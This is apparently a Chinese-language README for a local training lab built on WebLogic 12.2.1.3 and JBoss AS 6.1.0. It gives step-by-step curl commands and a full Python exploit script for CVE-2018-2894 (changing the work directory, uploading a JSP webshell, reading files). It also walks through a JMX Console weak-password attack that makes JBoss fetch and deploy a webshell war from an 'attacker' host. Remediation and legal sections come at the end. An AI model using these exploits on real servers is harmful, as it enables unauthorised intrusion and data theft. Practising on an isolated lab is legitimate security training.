# Java 中间件文件上传靶场（WebLogic + JBoss）

两个真实中间件、两类文件上传打法，独立编排，端口只绑 `127.0.0.1`。

- **L1 WebLogic 12.2.1.3**：CVE-2018-2894，WSTC 任意文件上传 → webshell → 读 flag
- **L2 JBoss AS 6.1.0**：JMX Console 弱口令 → `MainDeployer.deploy()` 远程拉 war → getshell

两个镜像都是 amd64，在 arm64 Mac 上靠 Rosetta 模拟运行，实测可启动（WebLogic 约 40 秒，JBoss 约 10 秒）。

## 启动

```bash
./middleware-upload/up.sh
```

`up.sh` 做三件事：构建攻击者的 war 托管容器 → 起三个服务 → 等就绪并打印入口。
首次构建约 1 分钟；WebLogic 镜像约 1.65 GB，已提前拉到本地。

停止：

```bash
docker compose -f middleware-upload/compose.yml down
```

## 入口与凭据

| 服务 | 地址 | 凭据 |
|---|---|---|
| WebLogic 控制台 | http://127.0.0.1:19501/console | `weblogic` / `Oracle@123` |
| WebLogic WSTC | http://127.0.0.1:19501/ws_utc/config.do | 无需认证（漏洞点） |
| JBoss JMX Console | http://127.0.0.1:19502/jmx-console/ | `admin` / `vulhub` |
| war 托管 | http://127.0.0.1:19503/shell.war | 无需认证 |

flag：

- WebLogic：`SECLAB{WEBLOGIC_CVE2018_2894_WSTC_UPLOAD}`，容器内 `/flag_weblogic`
- JBoss：`SECLAB{JBOSS_JMX_WAR_DEPLOY_RCE}`，容器内 `/flag_jboss`

## 一键 PoC

```bash
python3 middleware-upload/poc/exploit.py weblogic
python3 middleware-upload/poc/exploit.py jboss
python3 middleware-upload/poc/exploit.py weblogic --read /etc/hostname
python3 middleware-upload/poc/exploit.py jboss --read /etc/hostname
```

脚本只用 Python 标准库（`urllib.request` + 手拼 multipart + `xml.etree`），macOS 自带 python3 直接跑。

## L1 手动复现（WebLogic CVE-2018-2894）

### 漏洞是什么

WebLogic 开发模式下默认开启 Web Service Test Client（`/ws_utc/`）。它的配置页允许改「Work Home Dir」，
而「安全」标签的 keystore 上传接口允许上传任意文件。两者结合：把工作目录指到 web 根目录下的静态资源目录，
再传一个 JSP，就能直接访问执行。生产模式默认不开 WSTC，所以必须有开发模式这个前提。

### 四步打穿

1. 改工作目录到 WSTC 的静态 css 目录（URL 可访问，无需认证）：

```bash
CSSDIR='/u01/oracle/user_projects/domains/base_domain/servers/AdminServer/tmp/_WL_internal/com.oracle.webservices.wls.ws-testclient-app-wls/4mcj4y/war/css'
curl -s -X POST 'http://127.0.0.1:19501/ws_utc/resources/setting/options' \
  --data-urlencode 'setting_id=general' \
  --data-urlencode "BasicConfigOptions.workDir=$CSSDIR" \
  --data-urlencode 'BasicConfigOptions.proxyHost=' \
  --data-urlencode 'BasicConfigOptions.proxyPort=80'
# <?xml ...><result><state>ok</state><desc>Save successfully</desc></result>
```

2. 通过 keystore 接口上传 JSP：

```bash
curl -s -X POST 'http://127.0.0.1:19501/ws_utc/resources/setting/keystore' \
  -F 'ks_name=lab' -F 'ks_password=' -F 'ks_password_changed=false' \
  -F 'ks_edit_mode=false' \
  -F 'ks_filename=@middleware-upload/www/shell.jsp;filename=shell.jsp'
# 返回 XML 里的 <id> 是时间戳，上传文件名 = <id>_shell.jsp
```

3. 访问 webshell（用上一步返回的 `<id>` 替换）：

```bash
curl -s 'http://127.0.0.1:19501/ws_utc/css/config/keystore/1795744859443_shell.jsp'
# SHELL_OK
```

4. 读 flag：

```bash
curl -s 'http://127.0.0.1:19501/ws_utc/css/config/keystore/1795744859443_shell.jsp?f=/flag_weblogic'
# SECLAB{WEBLOGIC_CVE2018_2894_WSTC_UPLOAD}
```

`4mcj4y` 这个 hash 由 CMS 生成，在真实环境不固定。获取绝对路径的三种思路：IIOP 回显里读服务器实例名、
故意填错路径让报错泄露、或者配合 XXE（CVE-2018-3246）。本靶场直接给出，省去路径探测的干扰。

## L2 手动复现（JBoss JMX Console）

### 漏洞是什么

JBoss AS 6 的 JMX Console 有 admin 弱口令。登录后可以调用任意 MBean 方法，其中
`jboss.system:service=MainDeployer` 的 `deploy(String)` 接受一个 URL，JBoss 会从该 URL 下载 war 并部署。
攻击者只要起一个 HTTP 服务托管恶意 war，就能 getshell。这是「弱口令 + 管理接口滥用」的组合，
不是代码层面的上传解析漏洞——实战中经常遇到，所以值得练。

### 三步打穿

1. 确认未认证访问被拒：

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:19502/jmx-console/
# 401
```

2. 调用 deploy（`methodIndex=17` 对应 `deploy(String)`，`arg0` 是容器内可达的 war 地址）：

```bash
curl -u 'admin:vulhub' -G 'http://127.0.0.1:19502/jmx-console/HtmlAdaptor' \
  --data-urlencode 'action=invokeOp' \
  --data-urlencode 'name=jboss.system:service=MainDeployer' \
  --data-urlencode 'methodIndex=17' \
  --data-urlencode 'arg0=http://attacker:8000/shell.war'
# HTTP 200，等 1~2 秒部署
```

3. 访问 webshell 并读 flag：

```bash
curl -s 'http://127.0.0.1:19502/shell/shell.jsp?f=/flag_jboss'
# SECLAB{JBOSS_JMX_WAR_DEPLOY_RCE}
```

如果需要重打，先 undeploy（`methodIndex=4`，`arg0` 同上的 war URL）。

## 对照实验（必要条件）

| 实验 | 变量 | 结果 | 结论 |
|---|---|---|---|
| WebLogic 生产模式 | `PRODUCTION_MODE=prod` | `/ws_utc/config.do` → 404；`begin.do` → 404 | WSTC 只在开发模式默认开启，这是漏洞前提 |
| JBoss 未认证 deploy | 去掉 Authorization 头 | → 401 | JMX Console 认证是必要门槛 |
| JBoss 错误口令 | `admin:wrongpass` | → 401 | 弱口令成立才能进入下一步 |

生产模式对照容器已删除，主靶场保持开发模式运行。

## 原理深挖

### 一、WebLogic：三个设计缺陷叠在一起

这一关不是「某个上传接口忘了校验后缀」，而是三个各自看起来合理的设计凑到了一起。
逐个看容器里的真实配置。

**缺陷 1：开发模式默认开启 WSTC，且大部分页面没有鉴权**

`compose.yml` 里 `PRODUCTION_MODE: dev`，启动脚本据此建域。WSTC 的 `WEB-INF/web.xml`
里只保护了一个不存在的路径，真正的配置页根本不在 `security-constraint` 里：

```xml
<security-constraint>
    <web-resource-collection>
        <web-resource-name>ProtectedArea</web-resource-name>
        <url-pattern>/no_auth_protect</url-pattern>
    </web-resource-collection>
    <auth-constraint>
        <role-name>Admin</role-name>
        <role-name>Deployer</role-name>
    </auth-constraint>
</security-constraint>

<!-- /placeHolder1 和 /placeHolder2 的 auth-constraint 整段被注释掉 -->

<security-constraint>
    <display-name>public</display-name>
    <web-resource-collection>
        <url-pattern>/images/*</url-pattern>
        <url-pattern>/js/tc/*</url-pattern>
        <url-pattern>/css/*</url-pattern>
    </web-resource-collection>
    <!-- 没有 auth-constraint = 任何人可读 -->
</security-constraint>
```

`/config.do` 不在任何受保护 URL 里 → 未认证可访问。`/css/*` 是 public → 传上去的文件
能被直接 GET。对照实验把 `PRODUCTION_MODE` 切到 `prod`，WSTC 整个不部署，`config.do`
返回 404——这就是为什么开发模式是前提。

**缺陷 2：工作目录可在页面里随便改，服务端不校验范围**

`js/tc/setting.js` 的 `save_options()` 把页面上所有 `input` / `textarea` 收集成字典，
直接 POST 到 `resources/setting/options`：

```javascript
var inputs = $('input,textarea');
var data = {};
for (var i = 0; i < inputs.length; i++) {
    var obj = $(inputs[i]);
    var key = obj.attr('name');
    var value = obj.val();
    data[key] = value;
}
var options = {
    url: 'resources/setting/options',
    type: 'post',
    dataType: 'xml',
    data: data
};
$.ajax(options);
```

`BasicConfigOptions.workDir` 只是其中一个普通 input。服务端没有检查「新目录是否还在
WSTestPageWorkDir 里面」，于是我们能把它指到 web 根下的 css 目录。**这一步是整个漏洞
的关键**：不改工作目录，文件照样能上传，但落在 `tmp/WSTestPageWorkDir`，HTTP 访问不到。

**缺陷 3：keystore 上传接口不看扩展名，落盘名带时间戳前缀**

`js/tc/setting_security.js` 里文件上传控件就是普通的 `type="file"`，字段名 `ks_filename`：

```javascript
input = $('<input type="file" name="ks_filename" id="ks_filename"/>')
    .attr('title', _key_store_file).appendTo(form);
```

提交到 `resources/setting/keystore`，服务端按「时间戳_原文件名」落盘。上传接口返回的 XML
把时间戳吐回来：

```xml
<keyStoreItem>
  <id>1795744859443</id>
  <name>lab</name>
  <keyStore>shell.jsp</keyStore>
  <password></password>
</keyStoreItem>
```

所以最终 URL = `/ws_utc/css/config/keystore/1795744859443_shell.jsp`。三段拼起来：
**能改工作目录（写到哪里）+ 能传任意后缀（写什么）+ 目标目录 web 可读（怎么执行）**。

### 二、JBoss：弱口令把合法部署能力交给了陌生人

JBoss 这一关没有「上传解析漏洞」——war 部署本来就是管理员的合法功能。问题在于谁能用。

**缺陷 1：口令是可预测的环境变量，明文写进 properties**

`compose.yml` 里 `JBOSS_PASS: vulhub`，镜像的 `/set_jboss_admin_pass.sh` 直接写文件：

```bash
PASS=${JBOSS_PASS:-"vulhub"}
echo "admin:${PASS}" > /jboss-6.1.0.Final/server/default/conf/props/jmx-console-users.properties
echo "admin:${PASS}" > /jboss-6.1.0.Final/server/default/conf/props/jbossws-users.properties
```

实测容器里文件内容就是一行 `admin:vulhub`。`/run.sh` 再以 `--host=0.0.0.0` 启动，
JMX Console 对所有网卡开放。

**缺陷 2：MBean 方法被映射成 HTTP GET 参数**

`/jmx-console/HtmlAdaptor` 把 `invokeOp` 变成 URL 参数。实测 `inspectMBean` 返回的
`jboss.system:service=MainDeployer` 方法表里，`methodIndex=17` 是 `deploy(String)`，
参数名 `arg0`：

```
17  deploy  →  void
    p1 : java.lang.String   (name='arg0')
```

于是这条请求等于调用 `MainDeployer.deploy("http://attacker:8000/shell.war")`：

```
GET /jmx-console/HtmlAdaptor?action=invokeOp
    &name=jboss.system:service=MainDeployer
    &methodIndex=17
    &arg0=http://attacker:8000/shell.war
Authorization: Basic YWRtaW46dnVs...
```

**缺陷 3：部署源是 URL，拉包动作由服务端发起**

传统上传点要你把 bytes 传过去，这里只要给一个 URL，JBoss 自己去下载。攻击链因此分成
两台机器：attacker 容器 (`19503`) 托管 war，JBoss 容器 (`19502`) 主动拉取。
war 包根目录下放 `shell.jsp`，部署到 `/shell/` 上下文，直接 GET `/shell/shell.jsp` 就执行。

对照实验：去掉 Authorization 头、或把口令换成 `wrongpass`，同一个 deploy 请求都返回 401。
**弱口令是这条链唯一的门**，门开了后面全是合法功能。

### 三、两类漏洞的共同点与差异

- WebLogic 是**应用功能被滥用成上传点**：本来是改测试工具的工作目录和 keystore，没有「上传」这个业务
- JBoss 是**管理接口权限丢失**：部署能力是合法的，弱口令让任何人都能调用
- 共同点：都要从「配置/管理面」跨到「web 可执行面」。WebLogic 靠可改的 workDir，JBoss 靠 war 部署到 context
- 所以修复思路也不同：WebLogic 要收窄配置权限和路径范围，JBoss 要收口管理入口和凭据

---

## PoC 脚本逐段解读

### 0. 先看整体：真实运行输出

脚本 `poc/exploit.py` 用系统自带 python3 就能跑，无第三方依赖。两条命令的实际输出：

```
$ python3 poc/exploit.py weblogic
[*] 目标 WebLogic 12.2.1.3 @ http://127.0.0.1:19501
[1] WSTC 配置页 HTTP 200
[2] 改 Work Home Dir HTTP 200 → <?xml version="1.0" encoding="UTF-8"?><result><state>ok</state><desc>Save successfully</desc></resul
[3] 上传 JSP HTTP 200
[4] webshell URL: http://127.0.0.1:19501/ws_utc/css/config/keystore/1795744859443_shell.jsp
[5] 访问 shell HTTP 200 → SHELL_OK
[6] 读取 /flag_weblogic → SECLAB{WEBLOGIC_CVE2018_2894_WSTC_UPLOAD}

$ python3 poc/exploit.py jboss
[*] 目标 JBoss AS 6.1.0 @ http://127.0.0.1:19502
[1] JMX Console 未认证 HTTP 401
[2] 调用 MainDeployer.deploy HTTP 200
[3] webshell 就绪（第 1 次探测）→ SHELL_OK
[4] 读取 /flag_jboss → SECLAB{JBOSS_JMX_WAR_DEPLOY_RCE}
```

输出里的 `[1]`~`[6]` 和 `[1]`~`[4]` 一一对应后面 `weblogic_exploit()` /
`jboss_exploit()` 里的六个/四个阶段。第 4 步那个 `1795744859443` 是服务端返回的
时间戳，不是脚本写死的——重跑会变。

### 1. 函数总览（7 个函数，行号为实测）

代码共 217 行。按「地基 → 拼装 → 子命令 → 调度」的顺序读：

- `request()` — 49~56 行（8 行）：所有 HTTP 请求的底层，见 §3
- `form_post()` — 59~63 行（5 行）：表单 POST，见 §4
- `multipart_post()` — 66~86 行（21 行）：手拼 multipart 上传，见 §5
- `basic_auth_header()` — 89~93 行（5 行）：Basic 认证头，见 §6
- `weblogic_exploit()` — 99~156 行（58 行）：WebLogic 六阶段链，见 §7
- `jboss_exploit()` — 162~202 行（41 行）：JBoss 四阶段链，见 §8
- `main()` — 205~213 行（9 行）：参数解析和分派，见 §9（外加 216~217 行的 `__main__` 入口）

建议阅读顺序：先 §9 看整体怎么分派 → §3 看请求怎么发 → §5 看最难的手拼 multipart →
§7 和 §8 看两条利用链 → 最后回头看 §4、§6 这两个小工具。

### 2. 先立前提：HTTP 报文在网线上长什么样

后面所有函数都在拼这四样东西。一个 HTTP 请求是纯文本：

```
POST /path HTTP/1.1          ← 请求行：方法 + 路径 + 版本
Host: 127.0.0.1:19501        ← 请求头，一行一个 key: value
Content-Type: ...            ← 头里声明 body 怎么解析
                             ← 空行（头的结束标志，不能少）
key=value&key2=value2        ← 请求体，可为空
```

`urllib.request.Request(url, data=..., method=...)` 帮你生成请求行和 Host 头，
我们只负责给 `data`（body）和 `headers`（其余头）。理解这点，下面几个函数就都是在回答
「body 和 header 分别填什么」。

### 3. `request()`：地基函数（49~56 行）

```python
def request(method, url, data=None, headers=None, timeout=20):
    """发一个 HTTP 请求，返回 (status, body_text)。不跟随 302 之外的跳转。"""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
```

- `def request(method, url, data=None, headers=None, timeout=20)`：五个参数。
  `data=None` 时是 GET，传 bytes 时是 POST；`headers` 默认 `{}` 而不是 `None`，
  避免调用方每次都判断。
- `urllib.request.Request(...)`：构造请求对象，**此时还没发出去**。
- `with urllib.request.urlopen(req, timeout=timeout) as resp`：真正发请求。`with` 保证
  连接用完关闭，连接泄漏在循环探测时会拖垮脚本。
- `resp.read().decode("utf-8", "replace")`：body 是 bytes，要转字符串。`replace` 表示遇到
  非法 UTF-8 字节用 `?` 代替，不抛异常——WSTC 的响应里混着二进制时不会中断。
- `except urllib.error.HTTPError as e`：HTTP 4xx/5xx 在 urllib 里是**异常**不是返回值。
  这里捕获后把状态码和 body 一起返回，所以调用方才能写 `if code != 200`。
- 返回 `(status, body_text)` 二元组，后面全部函数都按这个格式解包。

### 4. `form_post()`：表单 POST（59~63 行）

```python
def form_post(url, fields):
    """application/x-www-form-urlencoded POST。"""
    data = urllib.parse.urlencode(fields).encode("utf-8")
    return request("POST", url, data=data,
                   headers={"Content-Type": "application/x-www-form-urlencoded"})
```

- `urllib.parse.urlencode(fields)`：把字典变成 `key=value&key2=value2`，并对 value 做
  URL 编码（空格变 `+`、斜杠变 `%2F`）。WebLogic 的 css 路径里有大量 `/`，必须编码。
- `.encode("utf-8")`：urlencode 返回 str，而 `Request.data` 要 bytes。
- `Content-Type: application/x-www-form-urlencoded`：告诉服务端按表单解析。
- 这个函数只被 `weblogic_exploit()` 的「改工作目录」用一次。

### 5. `multipart_post()`：手拼 multipart（66~86 行）

这是脚本里最需要逐行看的函数。urllib 没有内置 multipart，requests 又不能用，只能自己拼。

```python
def multipart_post(url, fields, file_field, filename, content):
    """
    手拼 multipart/form-data。urllib 没有内置 multipart，只能自己拼。
    边界用固定字符串 + 内容长度，避免依赖第三方库。
    """
    boundary = "----SecLabBoundary7MA4YWxk"
    parts = []
    for k, v in fields.items():
        parts.append(
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{k}"\r\n\r\n'
            f"{v}\r\n"
        )
    parts.append(
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{file_field}"; filename="{filename}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    )
    body = ("".join(parts)).encode("utf-8") + content + f"\r\n--{boundary}--\r\n".encode()
    return request("POST", url, data=body,
                   headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
```

- `boundary = "----SecLabBoundary7MA4YWxk"`：分隔符。服务端靠它切分各字段，**必须**
  和 Content-Type 里声明的一致（第 86 行又用了一次）。
- `parts` 是字符串列表，一个 `for` 循环把普通字段逐个塞进去。每个字段长这样：

  ```
  ----SecLabBoundary7MA4YWxk
  Content-Disposition: form-data; name="ks_name"

  lab
  ```

  `name="{k}"` 两边是双引号，`\r\n\r\n` 是头与值的分隔（两个连续 CRLF）。
- 第 79~83 行单独拼文件字段，比普通字段多一个 `filename="shell.jsp"`，还带
  `Content-Type: application/octet-stream`。**服务端不校验这个 filename 的后缀**，
  这就是能传 JSP 的原因。
- 第 84 行是关键，拆开看：

  ```python
  body = ("".join(parts)).encode("utf-8") + content + f"\r\n--{boundary}--\r\n".encode()
  ```

  三段拼接：① 前面所有文本字段（str 转 bytes）；② `content` 是 JSP 原文的 bytes，
  直接接上不解码——如果先 decode 再 encode，二进制内容可能被破坏；③ 结束边界
  `--boundary--`，结尾两个连字符表示「没有更多字段了」，漏掉服务端会一直等。
- 第 85~86 行把 body 交给 `request()`，并在头里声明 `multipart/form-data; boundary=...`。
- 踩过的坑：普通字段的 `f"{v}\r\n"` 结尾必须是 CRLF 不是 LF，否则某些 servlet 容器
  解析出的 value 会多带一个换行，XML 校验就失败。

### 6. `basic_auth_header()`：Basic 认证头（89~93 行）

```python
def basic_auth_header(user, password):
    """生成 Basic 认证头（标准库 base64）。"""
    import base64
    token = base64.b64encode(f"{user}:{password}".encode()).decode()
    return {"Authorization": "Basic " + token}
```

- Basic 认证就是把 `用户名:密码` 做 base64，前面加 `Basic `。它**不是加密**，
  只是编码——抓包就能还原，所以叫弱口令风险不叫「口令泄露」。
- `import base64` 写在函数里而不是文件顶部：只有一个函数用，放这里作用域最小。
  Python 支持函数内 import，风格上和顶部 import 等价。
- `f"{user}:{password}".encode()` → str 变 bytes；`b64encode` 返回 bytes；`.decode()`
  再变回 str，才能拼进 header 字典。

### 7. `weblogic_exploit()`：WebLogic 六阶段（99~156 行）

```python
def weblogic_exploit(read_file):
    print("[*] 目标 WebLogic 12.2.1.3 @ " + WL_BASE)

    # 步骤 1：确认 WSTC 配置页可达（开发模式默认开启，生产模式默认关闭）
    code, _ = request("GET", WL_BASE + "/ws_utc/config.do")
    print(f"[1] WSTC 配置页 HTTP {code}")
    if code != 200:
        print("[!] WSTC 不可达，检查 PRODUCTION_MODE=dev")
        return 1

    # 步骤 2：把工作目录改成 web 可达的静态 css 目录
    # 这是漏洞关键点：上传文件落到 web 根目录，才能被直接访问执行
    code, body = form_post(WL_BASE + "/ws_utc/resources/setting/options", {
        "setting_id": "general",
        "BasicConfigOptions.workDir": WL_CSS_DIR,
        "BasicConfigOptions.proxyHost": "",
        "BasicConfigOptions.proxyPort": "80",
    })
    print(f"[2] 改 Work Home Dir HTTP {code} → {body.strip()[:100]}")
    if "<state>ok</state>" not in body:
        print("[!] 工作目录修改失败")
        return 1

    # 步骤 3：通过 keystore 上传接口传 JSP（filename 字段不校验扩展名）
    # 相对脚本位置找 shell.jsp，换机器/换工作目录也能跑
    jsp_path = Path(__file__).resolve().parent.parent / "www" / "shell.jsp"
    jsp = jsp_path.read_bytes()
    code, body = multipart_post(
        WL_BASE + "/ws_utc/resources/setting/keystore",
        {"ks_name": "lab", "ks_password": "", "ks_password_changed": "false",
         "ks_edit_mode": "false"},
        "ks_filename", "shell.jsp", jsp,
    )
    print(f"[3] 上传 JSP HTTP {code}")

    # 步骤 4：从返回 XML 里解析时间戳 ID（上传文件名 = <id>_<filename>）
    m = re.search(r"<keyStore>(.*?)</keyStore>", body)
    name = m.group(1) if m else "shell.jsp"
    m = re.search(r"<id>(\d+)</id>", body)
    if not m:
        print("[!] 没拿到时间戳 ID，响应：" + body[:300])
        return 1
    ts = m.group(1)
    shell_url = f"{WL_BASE}/ws_utc/css/config/keystore/{ts}_{name}"
    print(f"[4] webshell URL: {shell_url}")

    # 步骤 5：访问 shell，证明 JSP 被容器编译执行
    code, body = request("GET", shell_url)
    print(f"[5] 访问 shell HTTP {code} → {body.strip()[:80]}")
    if "SHELL_OK" not in body:
        print("[!] webshell 没执行")
        return 1

    # 步骤 6：读文件（默认读 flag）
    target = read_file or "/flag_weblogic"
    code, body = request("GET", shell_url + "?f=" + urllib.parse.quote(target))
    print(f"[6] 读取 {target} → {body.strip()}")
    return 0
```

对照开头那段输出逐阶段看：

- **阶段 1（102~107 行）**：`GET /ws_utc/config.do`。返回 200 说明 WSTC 开着，
  对应输出 `[1] WSTC 配置页 HTTP 200`。切成 `prod` 时这里就是 404，脚本直接 return 1。
- **阶段 2（109~120 行）**：`form_post()` 改 `BasicConfigOptions.workDir`，值来自常量
  `WL_CSS_DIR`。四个字段都要传——`setting.js` 是把页面上所有 input 一起提交的，
  少传一个可能被服务端当成「没改」。`"<state>ok</state>" not in body` 是**双条件判断**
  的一半：状态码 200 不够，还要 XML 里明确说 ok。对应 `[2]`。
- **阶段 3（122~132 行）**：`Path(__file__).resolve().parent.parent / "www" / "shell.jsp"`
  相对脚本位置找文件，换机器也能跑。`multipart_post()` 传 `ks_filename`，
  对应 `[3] 上传 JSP HTTP 200`。
- **阶段 4（134~143 行）**：两个正则从响应 XML 里抽 `<keyStore>`（文件名）和 `<id>`
  （时间戳）。`re.search(r"<id>(\d+)</id>", body)` 只取第一段数字，
  `m.group(1)` 才是那串 `1795744859443`。拼出 URL：

  ```python
  shell_url = f"{WL_BASE}/ws_utc/css/config/keystore/{ts}_{name}"
  ```

  对应输出 `[4] webshell URL: ...`。**注意这里不是硬编码时间戳**——服务端每次上传
  都给新 id，脚本必须动态解析。
- **阶段 5（145~150 行）**：GET 一次 shell，`if "SHELL_OK" not in body` 才判定成功。
  只看 `code == 200` 不够：404 页面的 HTML 也可能被某个反向代理返回 200。对应 `[5]`。
- **阶段 6（152~156 行）**：`read_file or "/flag_weblogic"`——`or` 是「没传就用默认值」。
  `urllib.parse.quote(target)` 把路径里的 `/` 编码成 `%2F`，避免和 URL 路径分隔符混淆。
  对应 `[6] 读取 ...`。

### 8. `jboss_exploit()`：JBoss 四阶段（162~202 行）

```python
def jboss_exploit(read_file):
    print("[*] 目标 JBoss AS 6.1.0 @ " + JB_BASE)

    # 步骤 1：未认证访问 JMX Console 应返回 401
    code, _ = request("GET", JB_BASE + "/jmx-console/")
    print(f"[1] JMX Console 未认证 HTTP {code}")
    if code != 401:
        print("[!] 预期 401，检查靶场是否正常")

    # 步骤 2：用弱口令调用 MainDeployer.deploy(String)，methodIndex=17
    # deploy 会从 arg0 的 URL 拉取 war 并部署到 /shell/
    params = urllib.parse.urlencode({
        "action": "invokeOp",
        "name": "jboss.system:service=MainDeployer",
        "methodIndex": "17",
        "arg0": JB_WAR_URL,
    })
    code, _ = request("GET", JB_JMX + "?" + params,
                      headers=basic_auth_header("admin", "vulhub"), timeout=60)
    print(f"[2] 调用 MainDeployer.deploy HTTP {code}")
    if code != 200:
        print("[!] 部署失败，查 docker logs middleware-jboss")
        return 1

    # 步骤 3：等 war 部署完（通常 1~2 秒）
    for i in range(15):
        code, body = request("GET", JB_SHELL)
        if code == 200:
            print(f"[3] webshell 就绪（第 {i+1} 次探测）→ {body.strip()[:60]}")
            break
        import time
        time.sleep(2)
    else:
        print("[!] webshell 未就绪")
        return 1

    # 步骤 4：读文件
    target = read_file or "/flag_jboss"
    code, body = request("GET", JB_SHELL + "?f=" + urllib.parse.quote(target))
    print(f"[4] 读取 {target} → {body.strip()}")
    return 0
```

- **阶段 1（165~169 行）**：`GET /jmx-console/` 期望 401。这里返回的 `code` 没用于
  提前 return，只是打印——因为我们要证明的是「未认证进不来」，即使它意外返回 200，
  后面的 deploy 也能照常测。对应 `[1] JMX Console 未认证 HTTP 401`。
- **阶段 2（171~184 行）**：`urllib.parse.urlencode()` 把四个参数拼进 query string。
  实际发出的 URL 是：

  ```
  /jmx-console/HtmlAdaptor?action=invokeOp&name=jboss.system%3Aservice%3DMainDeployer&methodIndex=17&arg0=http%3A%2F%2Fattacker%3A8000%2Fshell.war
  ```

  `name=jboss.system:service=MainDeployer` 里的冒号和等号被编码成 `%3A`、`%3D`，
  服务端会还原。`methodIndex=17` 是 `deploy(String)`，`arg0` 是 war 地址。
  `timeout=60` 比其他请求长，因为 JBoss 要真的去下载 war。对应 `[2]`。
- **阶段 3（186~196 行）**：`for i in range(15)` 循环探测，最多 15 次、每次 2 秒。
  `for...else` 是 Python 特有写法：循环**自然结束**（没 break）才执行 `else`，
  也就是 30 秒内 shell 都没就绪就 return 1。实测第 1 次就命中，对应
  `[3] webshell 就绪（第 1 次探测）→ SHELL_OK`。
- **阶段 4（198~202 行）**：同样 `?f=` 读文件，默认 `/flag_jboss`。对应 `[4]`。

### 9. `main()` 与 `__main__`：参数解析和调度（main 205~213 行 + 尾部 216~217 行）

```python
def main():
    parser = argparse.ArgumentParser(description="Java 中间件文件上传靶场 PoC")
    parser.add_argument("target", choices=["weblogic", "jboss"], help="选择靶场")
    parser.add_argument("--read", help="要读的文件，默认读各自 flag")
    args = parser.parse_args()

    if args.target == "weblogic":
        return weblogic_exploit(args.read)
    return jboss_exploit(args.read)
```

- `argparse.ArgumentParser(description=...)`：标准库命令行解析器。
- `add_argument("target", choices=["weblogic", "jboss"])`：位置参数，只能是两个值之一，
  传错会自动打印 usage 并退出。`choices` 省掉自己写 `if target not in ...`。
- `add_argument("--read", help=...)`：可选参数，不加就是 `None`。
- `args.target == "weblogic"` 用 `if` 判断后 **return**，最后直接 `return jboss_exploit(...)`。
  这里两个分支互斥，用 `if/else` 也行；写成两个 return 是因为每条链返回值都是退出码，
  提前返回更短。
- `if __name__ == "__main__"`：文件被直接执行时为真，被 `import` 时为假。
  `sys.exit(main())` 把子命令的返回值（0 成功 / 1 失败）变成进程退出码，
  shell 里可以用 `&&` 串后续命令。

### 10. 常量块（31~43 行）

```python
WL_BASE = "http://127.0.0.1:19501"
JB_BASE = "http://127.0.0.1:19502"

WL_CSS_DIR = (
    "/u01/oracle/user_projects/domains/base_domain/servers/AdminServer/"
    "tmp/_WL_internal/com.oracle.webservices.wls.ws-testclient-app-wls/4mcj4y/war/css"
)

JB_JMX = JB_BASE + "/jmx-console/HtmlAdaptor"
JB_WAR_URL = "http://attacker:8000/shell.war"
JB_SHELL = JB_BASE + "/shell/shell.jsp"
```

相邻字符串字面量会自动拼接（`"a" "b"` 等于 `"ab"`），所以 `WL_CSS_DIR` 拆两行写
不需要 `+`。`JB_WAR_URL` 用 `attacker` 而不是 `127.0.0.1:19503`——这是 compose 网络里的
容器名，JBoss 容器只能这样找到 attacker；从宿主机访问才用 19503。

### 11. 想自己改，从哪下手

- **换 webshell**：改 `www/shell.jsp`，重跑 `./middleware-upload/up.sh` 或只重新生成 war
  （`setup.sh` 里的 zipfile 段落）。PoC 不用动。
- **换目标端口**：改 `compose.yml` 的 `ports` 左侧，再同步 `WL_BASE` / `JB_BASE`。
- **改 WebLogic 路径**：如果目标环境的 `4mcj4y` hash 不同，只改 `WL_CSS_DIR`。
  真实环境不知道这个 hash 时，用 IIOP 回显、报错泄露或 XXE 探测，见 L1 手动复现那节。
- **加重试/并发**：动 `request()` 的 timeout 和异常处理要格外小心——它返回的
  `(status, body)` 被所有上层依赖，改成抛异常会让全部 `if code != 200` 失效。
- **别动的部分**：`multipart_post()` 第 84 行的三段拼接和 boundary 一致性、
  `weblogic_exploit()` 阶段 4 的两个正则。这两处错了会分别导致「上传 400」和
  「拿不到时间戳、拼错 URL」，报错信息离根因很远，很难查。

---

## 踩过的坑

- **JBoss 部署 war 报 `Premature end of file`**：第一次生成的 `WEB-INF/web.xml` 是自闭合标签
  （`<web-app .../>`），JBoss 6 的 XML 绑定器解析失败。补全成带 `version="2.5"` 和 schemaLocation 的
  完整根元素后解决。war 用 Python `zipfile` 现场生成，见 `setup.sh`。
- **宿主机 HTTP 服务容器访问不到**：Mac Docker 里 `host.docker.internal` 在部分网络模式下不通。
  改成 compose 内的 `attacker` 服务 + network alias，JBoss 用 `http://attacker:8000/shell.war` 拉取，稳定。
- **WebLogic 上传文件时间戳固定**：同一个 keystore 名字 `lab` 会覆盖旧记录，重复 PoC 时时间戳不变。
  这不是假阳性——每次 PoC 都会重新上传，返回的 XML 是本次请求的真实响应。
- **arm64 跑 amd64 镜像**：必须写 `platform: linux/amd64`，不写会拉到 no matching manifest。
  实测 Rosetta 下 WebLogic 约 40 秒启动，JBoss 约 10 秒，可用但别指望性能。

## 修复建议

**WebLogic CVE-2018-2894**

- 生产环境必须用生产模式（`PRODUCTION_MODE=prod`），WSTC 默认不启用
- 升级到 Oracle 2018 年 7 月 CPU 之后的补丁版本
- 如果必须用 WSTC，限制 `/ws_utc/*` 只能内网访问，且禁止改 Work Home Dir

**JBoss JMX Console**

- 删除 `/jmx-console` 和 `/admin-console` 的默认应用，或至少改强口令 + 限制来源 IP
- 不要把 JMX/管理端口暴露到公网
- 升级到 WildFly 新版本，JMX Console 默认不再这样暴露

## 法律边界

- **可以练**：自己搭的靶场、自己负责的服务器、拿到书面授权的渗透测试（有范围和窗口）、SRC 范围内测试
- **不可以**：任何未经授权的真实系统。中国《刑法》285/286 条、《网络安全法》第 27 条对非法侵入、
  非法获取数据、破坏系统都有明确规定；其他司法辖区有对应立法（如美国 CFAA）
- 常见误解：「我只是读了个文件」「我是搞安全的只是验证」「漏洞本来就存在」「脚本是别人写的」——
  这些都不影响行为定性，使用者同样要负责
